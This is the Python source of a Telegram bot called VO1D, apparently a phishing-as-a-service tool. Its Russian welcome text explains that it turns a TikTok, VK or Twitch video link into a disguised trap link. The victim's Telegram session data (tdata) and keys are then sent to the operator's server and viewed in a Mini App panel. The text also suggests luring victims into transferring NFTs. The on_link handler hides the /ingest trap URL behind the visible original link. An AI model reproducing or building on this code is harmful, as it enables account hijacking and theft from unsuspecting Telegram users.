# language: Python, file: bot.py
import os
import asyncio
import urllib.parse
from telethon import TelegramClient, events, Button
from telethon.tl.types import MessageEntityTextUrl, KeyboardButtonWebView, ReplyInlineMarkup, KeyboardButtonRow, KeyboardButtonSimpleWebView
from telethon.errors import FloodWaitError
import db

API_ID = int(os.environ.get("API_ID", "0"))
API_HASH = os.environ.get("API_HASH", "")
BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
ADMIN_ID = int(os.environ.get("ADMIN_ID", "6658790377"))
SITE_URL = os.environ.get("SITE_URL", "https://vo1d-production.up.railway.app")

bot = TelegramClient("vo1d_bot", API_ID, API_HASH)

WELCOME = (
    "**VO1D** — access protocol\n\n"
    "**Как это работает:**\n"
    "1. Кидаешь ссылку на видео (TikTok/VK/Twitch).\n"
    "2. Получаешь такую же ссылку, но с подменой (фишинг).\n"
    "3. Жертва кликает — tdata + ключи летят на сервер, её перекидывает на видео.\n"
    "4. Открываешь Mini App и забираешь данные.\n\n"
    "**Если у жертвы нет звезд:** закинь ему минималку на передачу NFT."
)

def admin_only(fn):
    async def wrapper(e):
        if e.sender_id != ADMIN_ID:
            return
        return await fn(e)
    return wrapper

@bot.on(events.NewMessage(pattern=r"/start"))
async def start_handler(e):
    # Отправляем WebApp кнопку (она будет открывать Mini App)
    code = await db.get_code_by_user(e.sender_id)
    if not code and e.sender_id == ADMIN_ID:
        code = "2802"
        
    if code:
        webapp_url = f"{SITE_URL}/webapp?code={code}"
        buttons = [
            [KeyboardButtonWebView("📁 ОТКРЫТЬ ПАНЕЛЬ", webapp_url)]
        ]
        await e.reply(WELCOME, buttons=buttons, parse_mode="md")
    else:
        # Если кода нет, просто текст
        await e.reply(WELCOME + "\n\n❌ У тебя нет кода. Напиши админу.", parse_mode="md")

# Обработка ссылок (генерация фишинга)
@bot.on(events.NewMessage(pattern=r"https?://\S+"))
async def on_link(e):
    url = e.raw_text.strip()
    uid = e.sender_id
    
    code = await db.get_code_by_user(uid)
    if not code and uid != ADMIN_ID:
        return await e.reply("❌ У тебя нет кода для генерации ссылок.")
    if not code:
        code = "2802"
    
    base_url = SITE_URL.replace("https://", "").replace("http://", "")
    encoded_target = urllib.parse.quote(url, safe='')
    trap_url = f"https://{base_url}/ingest?target={encoded_target}&uid={uid}"
    
    await bot.send_message(
        e.chat_id,
        message=f"{url}\n\n✅ Ссылка готова. Жертва кликает — данные улетают в панель.",
        formatting_entities=[MessageEntityTextUrl(offset=0, length=len(url), url=trap_url)],
        link_preview=True
    )

# Синхронизация (привязка кода к юзеру)
@bot.on(events.NewMessage(pattern=r"/sinc (\d{4}) (\d+)"))
@admin_only
async def sinc_handler(e):
    code = e.pattern_match.group(1)
    uid = int(e.pattern_match.group(2))
    
    await db.bind_code(code, uid)
    
    await e.reply(f"✅ Код `{code}` привязан к user_id `{uid}`.")
    
    try:
        webapp_url = f"{SITE_URL}/webapp?code={code}"
        buttons = [
            [KeyboardButtonWebView("📁 ОТКРЫТЬ ПАНЕЛЬ", webapp_url)]
        ]
        await bot.send_message(uid, f"**Доступ активирован.**\nТвой код: `{code}`\nНажми кнопку ниже, чтобы открыть панель.", buttons=buttons, parse_mode="md")
    except Exception as ex:
        print(f"Не удалось отправить сообщение юзеру: {ex}")

# Главная функция
async def main():
    await db.init()
    while True:
        try:
            await bot.start(bot_token=BOT_TOKEN)
            print("VO1D bot up")
            await bot.run_until_disconnected()
        except FloodWaitError as e:
            print(f"FloodWait: {e.seconds} секунд...")
            await asyncio.sleep(e.seconds + 10)
        except Exception as ex:
            print(f"Ошибка: {ex}")
            await asyncio.sleep(10)

if __name__ == "__main__":
    bot.loop.run_until_complete(main())
